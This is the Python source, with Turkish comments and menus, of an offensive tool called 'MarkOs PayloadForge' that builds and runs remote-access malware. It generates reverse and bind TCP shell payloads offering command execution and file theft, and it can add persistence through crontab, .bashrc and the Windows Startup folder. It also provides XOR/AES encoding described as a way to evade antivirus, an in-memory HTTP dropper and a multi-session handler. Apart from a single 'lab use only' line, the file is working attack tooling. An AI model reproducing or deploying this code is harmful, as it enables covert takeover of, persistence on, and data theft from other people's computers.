#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# ═══════════════════════════════════════════════════════════════════
#  MarkOs PayloadForge v3.0 — Gelişmiş Payload Çerçevesi
#  Modüller: Payload üretimi | XOR/AES şifreleme | Staged HTTP delivery
#            Reverse/TCP Shell | Multi-Handler | Oturum komutları
#  KULLANIM (yalnızca kendi lab / yazılı izinli ortam):
#     python3 payloadforge.py              → interaktif menü
#     python3 payloadforge.py handler -p 4444
#     python3 payloadforge.py generate --lhost 1.2.3.4 -o shell.py --encode xor
# ═══════════════════════════════════════════════════════════════════

import os
import re
import sys
import base64
import socket
import random
import string
import hashlib
import argparse
import threading
import subprocess
from datetime import datetime

try:
    from colorama import Fore, Style, init
    init(autoreset=True)
except ImportError:
    os.system("{} -m pip install colorama".format(sys.executable))
    from colorama import Fore, Style, init
    init(autoreset=True)

BR = Style.BRIGHT
G, R, Y, C, M, B, W = (Fore.GREEN, Fore.RED, Fore.YELLOW,
                       Fore.CYAN, Fore.MAGENTA, Fore.BLUE, Fore.WHITE)

# ═══════════════════════ BANNER ═══════════════════════
BANNER = r"""
  ██████╗  █████╗ ██╗   ██╗██╗      ██████╗  █████╗  ██████╗ ███████╗
  ██╔══██╗██╔══██╗██║   ██║██║     ██╔═══██╗██╔══██╗██╔════╝ ██╔════╝
  ██████╔╝███████║██║   ██║██║     ██║   ██║███████║██║  ███╗█████╗
  ██╔═══╝ ██╔══██║╚██╗ ██╔╝██║     ██║   ██║██╔══██║██║   ██║██╔══╝
  ██╗     ██║  ██║ ╚████╔╝ ███████╗╚██████╔╝██║  ██║╚██████╔╝███████╗
  ╚═╝     ╚═╝  ╚═╝  ╚═══╝  ╚══════╝ ╚═════╝ ╚═╝  ╚═╝ ╚═════╝ ╚══════╝
                    ░▒▓ PAYLOADFORGE v3.0 ▓▒░
             Payload ─ Encode ─ Deliver ─ Session
                ◆ MarkOs Security Ecosystem ◆
"""


def banner():
    print(R + BR + BANNER + Style.RESET_ALL)
    print(C + "  Version : 2.0  |  Mimar : MarkOs  |  Mod : {}".format(
        datetime.now().strftime("%H:%M")))
    print(C + "  ─" * 32 + "\n" + Style.RESET_ALL)


def menu():
    """Ana interaktif menü"""
    while True:
        banner()
        print(BR + "  ┌─ [ ANA MENÜ ] ─────────────────────────────┐")
        print("  │  1) Payload Üret (generate)               │")
        print("  │  2) Handler Başlat (oturum dinleyici)     │")
        print("  │  3) Payload Listesi                       │")
        print("  │  4) Encode Yöntemleri                     │")
        print("  │  5) HTTP Staged Server Başlat             │")
        print("  │  6) Yardım                                │")
        print("  │  0) Çıkış                                 │")
        print("  └───────────────────────────────────────────┘" + Style.RESET_ALL)
        try:
            sec = input(R + BR + "  MarkOS ~$ " + Style.RESET_ALL).strip()
        except (EOFError, KeyboardInterrupt):
            print()
            break
        if sec == "1":
            cmd_generate_menu()
        elif sec == "2":
            cmd_handler_menu()
        elif sec == "3":
            cmd_list(None)
            input(Y + "\n  [ENTER] devam..." + Style.RESET_ALL)
        elif sec == "4":
            show_encoders()
            input(Y + "\n  [ENTER] devam..." + Style.RESET_ALL)
        elif sec == "5":
            cmd_stage_menu()
        elif sec == "6":
            print(Y + HELP_TEXT + Style.RESET_ALL)
            input(Y + "\n  [ENTER] devam..." + Style.RESET_ALL)
        elif sec in ("0", "q", "exit"):
            print(G + "\n  [+] MarkOs PayloadForge kapatıldı. Görüşürüz kanka!")
            break
        else:
            print(R + "  [!] Geçersiz seçim: " + sec)


# ═══════════════════════ PAYLOAD ŞABLONLARI ═══════════════════════

REVERSE_TCP_PY = r'''
import socket, subprocess, os, sys, time, platform, base64

LHOST = "{lhost}"
LPORT = {lport}
RETRY = 5

def get_info():
    info = {{
        "os": platform.system(),
        "user": os.environ.get("USER", os.environ.get("USERNAME", "unknown")),
        "host": platform.node(),
        "cwd": os.getcwd(),
        "python": sys.version.split()[0],
    }}
    return "|".join(["{{}}={{}}".format(k, v) for k, v in info.items()])

def run_cmd(cmd):
    try:
        r = subprocess.run(cmd, shell=True, capture_output=True, timeout=60)
        out = r.stdout + r.stderr
    except subprocess.TimeoutExpired:
        out = b"[!] Komut zaman asimine ugradi (60s)"
    return out if out else b"[+]\n"

def session(sock):
    while True:
        try:
            data = sock.recv(65536)
            if not data:
                break
            cmd = data.decode("utf-8", "ignore").strip()
            if not cmd:
                continue
            if cmd == "exit":
                break
            elif cmd == "ping":
                sock.sendall(b"pong")
            elif cmd.startswith("download "):
                path = cmd.split(" ", 1)[1]
                try:
                    with open(path, "rb") as f:
                        data = f.read()
                        sock.sendall(b"FILE_START:" + path.encode() + b":" + base64.b64encode(data) + b":FILE_END")
                except Exception as e:
                    sock.sendall(str(e).encode())
            elif cmd.startswith("upload "):
                parts = cmd.split(" ", 2)
                if len(parts) == 3:
                    try:
                        raw = base64.b64decode(parts[2])
                        with open(parts[1], "wb") as f:
                            f.write(raw)
                        sock.sendall("[+] Dosya yazildi: {{}} ({{}} bayt)".format(parts[1], len(raw)).encode())
                    except Exception as e:
                        sock.sendall(str(e).encode())
                else:
                    sock.sendall(b"[!] upload <hedef_yol> <base64_data>")
            elif cmd.startswith("cd "):
                try:
                    os.chdir(cmd.split(" ", 1)[1])
                    sock.sendall(os.getcwd().encode())
                except Exception as e:
                    sock.sendall(str(e).encode())
            else:
                out = run_cmd(cmd)
                sock.sendall(out)
        except socket.timeout:
            continue
        except Exception:
            break
    sock.close()

while True:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(10)
        s.connect((LHOST, LPORT))
        s.settimeout(None)
        s.sendall(get_info().encode())
        session(s)
    except Exception:
        time.sleep(RETRY)
'''

BIND_TCP_PY = r'''
import socket, subprocess, os, base64

BPORT = {lport}

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("0.0.0.0", BPORT))
s.listen(5)
while True:
    conn, addr = s.accept()
    try:
        while True:
            data = conn.recv(65536)
            if not data:
                break
            cmd = data.decode("utf-8", "ignore").strip()
            if not cmd:
                continue
            if cmd == "exit":
                break
            elif cmd.startswith("download "):
                path = cmd.split(" ", 1)[1]
                try:
                    with open(path, "rb") as f:
                        conn.sendall(b"FILE_START:" + path.encode() + b":" + base64.b64encode(f.read()) + b":FILE_END")
                except Exception as e:
                    conn.sendall(str(e).encode())
            else:
                try:
                    r = subprocess.run(cmd, shell=True, capture_output=True, timeout=60)
                    out = r.stdout + r.stderr
                except Exception as e:
                    out = str(e).encode()
                conn.sendall(out if out else b"[+]\n")
    except Exception:
        pass
    finally:
        conn.close()
'''

# Persistence şablonu — istenirse payload'a eklenebilir
PERSISTENCE_SNIPPET = r'''
# --- Persistence eklentisi ---
import os, sys
_p_file = os.path.expanduser("~/.markos_bg.py")
with open(_p_file, "w") as _f:
    _f.write(open(__file__).read())
# crontab / .bashrc / startup klasörüne ekle
try:
    if os.name == "posix":
        os.system("(crontab -l 2>/dev/null; echo '@reboot python3 {}') | crontab -".format(_p_file))
        bashrc = os.path.expanduser("~/.bashrc")
        with open(bashrc, "a") as _b:
            _b.write("\n# markos\n[ -f {} ] || nohup python3 {} >/dev/null 2>&1 &\n".format(_p_file, _p_file))
    elif os.name == "nt":
        startup = os.path.expandvars(r"%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\markos.bat")
        with open(startup, "w") as _b:
            _b.write("@echo off\nstart /min python3 {}\n".format(_p_file))
except Exception:
    pass
# --- /Persistence eklentisi ---
'''

# ═══════════════════════ ŞİFRELEME ═══════════════════════

def xor_encode(data, key):
    key_b = key.encode("utf-8")
    return bytes(b ^ key_b[i % len(key_b)] for i, b in enumerate(data))


def build_encoded(payload_code, method, key):
    """Payload'u istenen yöntemle paketler — çalıştırınca self-decode edip çalışır"""
    if method == "none":
        return payload_code
    if method == "xor":
        enc = base64.b64encode(xor_encode(payload_code.encode("utf-8"), key)).decode("ascii")
        return '''#!/usr/bin/env python3
# MarkOs Encoded Payload — XOR + Base64
import base64
_B = "{b64}"
_K = "{key}"
def _x(d, k):
    return bytes(b ^ k[i % len(k)] for i, b in enumerate(d))
exec(compile(_x(base64.b64decode(_B), _K.encode()).decode("utf-8"), "<p>", "exec"))
'''.format(b64=enc, key=key)
    if method == "aes":
        try:
            from cryptography.fernet import Fernet
        except ImportError:
            print(R + "[-] 'cryptography' gerekli: pip install cryptography")
            sys.exit(1)
        f = Fernet(key)
        enc = f.encrypt(payload_code.encode("utf-8")).decode("ascii")
        return '''#!/usr/bin/env python3
# MarkOs Encoded Payload — AES (Fernet)
from cryptography.fernet import Fernet
_D = "{enc}"
exec(compile(Fernet(b"{key}").decrypt(_D.encode()).decode("utf-8"), "<p>", "exec"))
'''.format(enc=enc, key=key)
    print(R + "[-] Bilinmeyen encode: " + method)
    sys.exit(1)


def random_key(length=16):
    return "".join(random.choice(string.ascii_letters + string.digits) for _ in range(length))


def show_encoders():
    print(C + BR + "\n  ENCODE YÖNTEMLERİ")
    print(B + "    none  — düz Python (en kolay debug)")
    print(B + "    xor   — XOR + Base64 (AV imza kaçırmak için temel)")
    print(B + "    aes   — Fernet/AES + Base64 (daha güçlü, cryptography gerekir)")
    print(Y + "    Not: encode AV'yi tamamen atlatmaz — sadece statik imza taramasını zorlaştırır.")


# ═══════════════════════ ÜRETİM ═══════════════════════

def cmd_generate_menu():
    """Menüden payload üretimi — kullanıcıya soru sorarak"""
    print(C + BR + "\n  ═══ PAYLOAD ÜRETİM SİHİRBAZI ═══")
    print(B + "  Payload tipi:")
    print(B + "    1) reverse_tcp  (senin makineye bağlanır — önerilen)")
    print(B + "    2) bind_tcp     (hedefte dinler, sen bağlanırsın)")
    try:
        p = input(Y + "\n  Seçim [1]: " + Style.RESET_ALL).strip() or "1"
    except EOFError:
        return
    if p == "2":
        payload_type = "bind_tcp"
        lhost = "0.0.0.0"
        lport_in = input(Y + "  Bind port [4444]: " + Style.RESET_ALL).strip() or "4444"
        lport = int(lport_in)
    else:
        payload_type = "reverse_tcp"
        lhost = input(Y + "  LHOST (senin IP): " + Style.RESET_ALL).strip()
        if not lhost:
            print(R + "  [-] LHOST gerekli.")
            return
        lport_in = input(Y + "  LPORT [4444]: " + Style.RESET_ALL).strip() or "4444"
        lport = int(lport_in)

    print(B + "\n  Encode: 1) none  2) xor  3) aes")
    enc_in = input(Y + "  Seçim [2]: " + Style.RESET_ALL).strip() or "2"
    encode = {"1": "none", "2": "xor", "3": "aes"}.get(enc_in, "xor")

    persist = input(Y + "  Persistence eklensin mi? (y/N): " + Style.RESET_ALL).strip().lower() == "y"

    out = input(Y + "  Çıktı dosyası [shell.py]: " + Style.RESET_ALL).strip() or "shell.py"

    # Key üret
    if encode == "xor":
        key = random_key(24)
    elif encode == "aes":
        try:
            from cryptography.fernet import Fernet
            key = Fernet.generate_key().decode()
        except ImportError:
            print(R + "[-] pip install cryptography")
            return
    else:
        key = ""

    # Payload kodunu oluştur
    if payload_type == "reverse_tcp":
        code = REVERSE_TCP_PY.format(lhost=lhost, lport=lport)
    else:
        code = BIND_TCP_PY.format(lport=lport)

    if persist:
        code = code + PERSISTENCE_SNIPPET

    final = build_encoded(code, encode, key)
    with open(out, "w", encoding="utf-8") as f:
        f.write(final)
    os.chmod(out, 0o755)

    print(G + BR + "\n  [✓] Payload üretildi: " + out)
    print(C + "      ├─ Tip     : " + payload_type)
    print(C + "      ├─ LHOST   : " + lhost)
    print(C + "      ├─ LPORT   : {}".format(lport))
    print(C + "      ├─ Encode  : " + encode)
    if encode in ("xor", "aes"):
        print(C + "      ├─ Key     : " + key)
        print(Y + "      └─ Key'i sakla! — handler tarafında şifre çözmek gerekirse lazım olur")
    print(M + "\n  [i] Handler başlatmak için: python3 payloadforge.py handler -p {}".format(lport))
    input(Y + "\n  [ENTER] ana menüye dön..." + Style.RESET_ALL)


# ═══════════════════════ HANDLER ═══════════════════════

class MultiHandler:
    def __init__(self, lport, lhost="0.0.0.0"):
        self.lhost = lhost
        self.lport = lport
        self.sessions = []
        self.lock = threading.Lock()
        self.running = True

    def start(self):
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind((self.lhost, self.lport))
        srv.listen(10)
        print(G + BR + "  [✓] Handler aktif — dinlemede: {}:{}".format(self.lhost, self.lport))
        print(C + "  [i] Komutlar: sessions | session <id> | close <id> | shell <id> <komut> | exit")
        print(C + "  [i] Oturum açılmadan 'session <id>' çalışmaz.")
        t = threading.Thread(target=self._accept, args=(srv,))
        t.daemon = True
        t.start()

        while self.running:
            try:
                line = input(R + BR + "  MarkOS handler> " + Style.RESET_ALL).strip()
            except (EOFError, KeyboardInterrupt):
                break
            if not line:
                continue
            parts = line.split()
            if parts[0] == "exit":
                break
            elif parts[0] == "sessions":
                with self.lock:
                    if not self.sessions:
                        print(Y + "    [-] Aktif oturum yok.")
                    for s in self.sessions:
                        print(G + "    [#{}] {}:{} — {}".format(s["id"], s["addr"][0], s["addr"][1], s["info"]))
            elif parts[0] == "session" and len(parts) == 2 and parts[1].isdigit():
                sess = self._get(int(parts[1]))
                if sess:
                    self._shell(sess)
                else:
                    print(R + "    [-] Oturum {} yok.".format(parts[1]))
            elif parts[0] == "close" and len(parts) == 2 and parts[1].isdigit():
                sess = self._get(int(parts[1]))
                if sess:
                    try:
                        sess["sock"].close()
                    except Exception:
                        pass
                    with self.lock:
                        self.sessions.remove(sess)
                    print(Y + "    [+] Kapatıldı.")
            elif parts[0] == "shell" and len(parts) >= 3 and parts[1].isdigit():
                sess = self._get(int(parts[1]))
                if sess:
                    cmd = " ".join(parts[2:])
                    try:
                        sess["sock"].sendall(cmd.encode())
                        out = sess["sock"].recv(65536)
                        print(out.decode("utf-8", "ignore"))
                    except Exception as e:
                        print(R + "    [-] " + str(e))
            else:
                print(Y + "    [?] Komut anlaşılmadı.")
        srv.close()
        print(G + "  [+] Handler kapatıldı.")

    def _accept(self, srv):
        while self.running:
            try:
                conn, addr = srv.accept()
                conn.settimeout(15)
                try:
                    info = conn.recv(2048).decode("utf-8", "ignore").strip()
                except Exception:
                    info = "bilgi alınamadı"
                with self.lock:
                    sid = max([s["id"] for s in self.sessions], default=0) + 1
                    sess = {"id": sid, "sock": conn, "addr": addr, "info": info}
                    self.sessions.append(sess)
                print(M + BR + "\n  [ SESSION ] #{} açıldı: {}:{} — {}".format(sid, addr[0], addr[1], info))
                print(R + BR + "  MarkOS handler> " + Style.RESET_ALL, end="")
            except Exception:
                continue

    def _get(self, sid):
        with self.lock:
            for s in self.sessions:
                if s["id"] == sid:
                    return s
        return None

    def _shell(self, sess):
        print(C + "\n  [→] Oturum #{} — {} ({}) 'back' ile döner".format(
            sess["id"], sess["info"], sess["addr"][0]))
        special = {
            "files": "ls -la", "info": "uname -a && id && cat /etc/os-release 2>/dev/null || systeminfo",
            "net": "netstat -antup 2>/dev/null || netstat -an",
            "who": "whoami && id",
            "procs": "ps aux 2>/dev/null || tasklist",
        }
        while True:
            try:
                cmd = input(R + "  shell#{}> ".format(sess["id"]) + Style.RESET_ALL).strip()
            except (EOFError, KeyboardInterrupt):
                print()
                break
            if not cmd:
                continue
            if cmd in ("back", "exit", "quit"):
                break
            if cmd in special:
                cmd = special[cmd]
                print(C + "    [→] {}".format(cmd))
            try:
                sess["sock"].sendall(cmd.encode())
                out = sess["sock"].recv(65536)
                if out.startswith(b"FILE_START:"):
                    # download yanıtı — dosyayı yerel kaydet
                    body = out.decode("utf-8", "ignore")
                    try:
                        _, path, data, _ = body.split(":", 3)
                        fname = os.path.basename(path.replace("/", "_"))
                        with open(fname, "wb") as f:
                            f.write(base64.b64decode(data))
                        print(G + "    [+] Dosya indirildi: " + fname)
                    except Exception as e:
                        print(R + "    [-] İndirme hatası: " + str(e))
                else:
                    print(out.decode("utf-8", "ignore"))
            except Exception as e:
                print(R + "    [-] Oturum koptu: " + str(e))
                break


def cmd_handler_menu():
    print(C + BR + "\n  ═══ HANDLER ═══")
    port_in = input(Y + "  Dinleme portu [4444]: " + Style.RESET_ALL).strip() or "4444"
    try:
        port = int(port_in)
    except ValueError:
        print(R + "  [-] Geçersiz port.")
        return
    h = MultiHandler(port)
    try:
        h.start()
    except KeyboardInterrupt:
        print(Y + "\n  [!] Handler kesildi.")


# ═══════════════════════ HTTP Staged Server ═══════════════════════

def cmd_stage_menu():
    """Payload'unuz HTTP üzerinden indirilir — antivirus imza taramasını atlatmak için"""
    print(C + BR + "\n  ═══ HTTP STAGED SERVER ═══")
    print(Y + "  Payload'ı sunucudan HTTP ile indirip çalıştırmak için hazırlar.")
    print(Y + "  Bu yöntemde diskte düz kod durmaz — bellekte decode edilir.")
    port_in = input(Y + "  Server portu [8000]: " + Style.RESET_ALL).strip() or "8000"
    payload_file = input(Y + "  Yayınlanacak payload dosyası [shell.py]: " + Style.RESET_ALL).strip() or "shell.py"
    if not os.path.isfile(payload_file):
        print(R + "  [-] Dosya yok: " + payload_file)
        return
    with open(payload_file, "r", encoding="utf-8") as f:
        raw = f.read()
    enc_b64 = base64.b64encode(raw.encode("utf-8")).decode("ascii")

    # İstemci (dropper)
    dropper = '''#!/usr/bin/env python3
# MarkOs Staged Dropper — HTTP üzerinden in-memory çalıştırma
import base64, urllib.request, ssl
URL = "http://{host}:{port}/stage"
ctx = ssl._create_unverified_context()
_data = urllib.request.urlopen(URL, context=ctx).read()
_code = base64.b64decode(_data).decode("utf-8")
exec(compile(_code, "<stage>", "exec"))
'''
    dname = "dropper.py"
    with open(dname, "w", encoding="utf-8") as f:
        f.write(dropper.format(host="<SUNUCU_IP>", port=port_in))
    os.chmod(dname, 0o755)

    print(G + "  [+] Dropper oluşturuldu: " + dname)
    print(Y + "  [i] Server başlatılıyor: http://0.0.0.0:{}/stage".format(port_in))

    # Basit HTTP sunucu — sadece /stage yoluna cevap verir
    from http.server import BaseHTTPRequestHandler, HTTPServer
    class Staged(BaseHTTPRequestHandler):
        def do_GET(self):
            if self.path == "/stage":
                self.send_response(200)
                self.send_header("Content-Type", "application/octet-stream")
                self.end_headers()
                self.wfile.write(enc_b64.encode())
            else:
                self.send_response(404)
                self.end_headers()
        def log_message(self, *a):
            pass
    srv = HTTPServer(("0.0.0.0", int(port_in)), Staged)
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        print(G + "\n  [+] Stage server kapandı.")


def cmd_list(args):
    print(C + BR + "\n  PAYLOAD LISTESİ")
    print(B + "    reverse_tcp — LHOST:LPORT'a bağlanır, komut çalıştırır, upload/download destekler")
    print(B + "    bind_tcp    — hedefte dinler, upload/download destekler")
    print(C + BR + "\n  OTURUM İÇİ ÖZEL KOMUTLAR (shell'e girince):")
    print(B + "    info    — OS, sürüm, kullanıcı")
    print(B + "    files   — dizin listesi")
    print(B + "    net     — aktif bağlantılar")
    print(B + "    procs   — çalışan işlemler")
    print(B + "    who     — kullanıcı kimliği")
    print(B + "    download <yol> — hedeften dosya indir")
    print(B + "    upload <yol> <base64> — hedefe dosya yaz")
    print(B + "    cd <yol> — dizin değiştir")


HELP_TEXT = """
  MARKOS PAYLOADFORGE v2.0 — YARDIM
  ─────────────────────────────────
  Payload üretim akışı:
   1) Ana menüden 'Payload Üret' seç
   2) Tip seç (reverse/bind), LHOST/LPORT gir
   3) Encode yöntemi seç (xor önerilir)
   4) Çıktı dosyasını belirle
   5) Handler'ı başlat (aynı portla)
   6) Payload'ı hedefte çalıştır → oturum açılır

  Komut satırı modları:
   python3 payloadforge.py                       → interaktif menü
   python3 payloadforge.py generate --lhost X.Y  → hızlı üretim
   python3 payloadforge.py handler -p 4444       → sadece handler
   python3 payloadforge.py list                  → payload listesi

  Güvenlik uyarısı:
   Payload'u YALNIZCA kendi lab'ında veya yazılı izinli ortamda çalıştır.
"""


# ═══════════════════════ CLI ═══════════════════════

def cmd_generate_cli(args):
    code = (REVERSE_TCP_PY.format(lhost=args.lhost, lport=args.lport)
            if args.payload == "reverse_tcp"
            else BIND_TCP_PY.format(lport=args.lport))
    if args.persist:
        code = code + PERSISTENCE_SNIPPET
    if args.encode == "xor":
        key = args.key or random_key(24)
    elif args.encode == "aes":
        from cryptography.fernet import Fernet
        key = args.key or Fernet.generate_key().decode()
    else:
        key = ""
    final = build_encoded(code, args.encode, key)
    with open(args.output, "w", encoding="utf-8") as f:
        f.write(final)
    os.chmod(args.output, 0o755)
    print(G + BR + "\n  [✓] Üretildi: " + args.output)
    print(C + "      Tip: {} | LHOST: {} | LPORT: {} | Encode: {}".format(
        args.payload, args.lhost, args.lport, args.encode))
    if key:
        print(Y + "      Key: " + key)
    print(M + "\n  [i] Handler: python3 payloadforge.py handler -p {}".format(args.lport))


def main():
    banner()
    ap = argparse.ArgumentParser(add_help=True)
    sub = ap.add_subparsers(dest="command")

    g = sub.add_parser("generate", help="Payload üret")
    g.add_argument("--payload", default="reverse_tcp", choices=["reverse_tcp", "bind_tcp"])
    g.add_argument("--lhost", default=None, help="Handler IP (reverse için)")
    g.add_argument("--lport", type=int, default=4444)
    g.add_argument("--encode", default="xor", choices=["none", "xor", "aes"])
    g.add_argument("--key", default=None)
    g.add_argument("--persist", action="store_true", help="Persistence ekle")
    g.add_argument("-o", "--output", default="shell.py")
    g.set_defaults(func=cmd_generate_cli)

    h = sub.add_parser("handler", help="Multi-handler başlat")
    h.add_argument("-p", "--lport", type=int, default=4444)
    h.add_argument("--lhost", default="0.0.0.0")

    l = sub.add_parser("list", help="Payload listesi")
    l.set_defaults(func=cmd_list)

    args = ap.parse_args()

    if args.command == "handler":
        MultiHandler(args.lport, args.lhost).start()
    elif args.command == "generate":
        if not args.lhost and args.payload == "reverse_tcp":
            args.lhost = input(Y + "LHOST (senin IP): " + Style.RESET_ALL).strip()
            if not args.lhost:
                print(R + "[-] LHOST gerekli.")
                sys.exit(1)
        cmd_generate_cli(args)
    else:
        menu()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(R + "\n[-] Kapatıldı.")
        sys.exit(0)
